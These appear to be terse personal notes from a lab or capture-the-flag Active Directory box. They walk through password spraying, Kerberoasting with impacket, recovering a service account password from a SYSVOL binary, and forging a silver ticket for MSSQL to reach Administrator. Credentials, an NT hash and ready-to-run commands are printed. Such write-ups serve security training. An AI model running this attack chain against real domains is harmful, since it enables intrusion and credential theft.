create firstname.lastname user list and 
pwd list Summer2023, Winter2023 etc (wtf)

```
impacket-GetUserSPNs nagoya-industries.com/fiona.clark:'Summer2023' -dc-ip 172.16.201.151 -debug -outputfile kerberoast.txt
``` 
get some creds, not enough, explore smb 
We can now use either the cracked service account or the domain user we got via spraying to access the domain shares.
There is an application in the scripts folder of the SYSVOL share. We download it & analyze it in DNSpy. This will yield us the credentials for the svc_helpdesk account we saw earlier.

```
svc_helpdesk: U299iYRmikYTHDbPbxPoYYfa2j4x4cdg
```

bh with this
# priv

Since the sql server is running in the context of the service user, we can impersonate the administator using silver tickets! You can get the NTHASH of "Service1" using python or online-tools. The Domain SID you can get via `Get-AdDomain`in powershell.

```
impacket-ticketer -nthash E3A0168BC21CFB88B95C954A5B18F57C -domain-sid S-1-5-21-1969309164-1513403977-1686805993 -domain nagoya-industries.com -spn MSSQL/nagoya.nagoya-industries.com -user-id 500 Administrator

export KRB5CCNAME=$PWD/Administrator.ccache
klist
```
/etc/krb5user.conf:

```
[libdefaults]
	default_realm = NAGOYA-INDUSTRIES.COM
	kdc_timesync = 1
	ccache_type = 4
	forwardable = true
	proxiable = true
    rdns = false
    dns_canonicalize_hostname = false
	fcc-mit-ticketflags = true

[realms]	
	NAGOYA-INDUSTRIES.COM = {
		kdc = nagoya.nagoya-industries.com
	}

[domain_realm]
	.nagoya-industries.com = NAGOYA-INDUSTRIES.COM
```

/etc/hosts:

```
127.0.0.1       localhost nagoya.nagoya-industries.com NAGOYA-INDUSTRIES.COM
```

Connect:

```
impacket-mssqlclient -k nagoya.nagoya-industries.com
...
SQL> select system_user;


--------------------------------------------------------------------------------------------------------------------------------

NAGOYA-INDAdministrator

SELECT * FROM OPENROWSET (BULK 'c:usersadministratordesktopproof.txt', SINGLE_CLOB) as correlation_name;
```


# OR
activate xp_cmdshell, get a shell and then exploit SeImpersonatePrivilege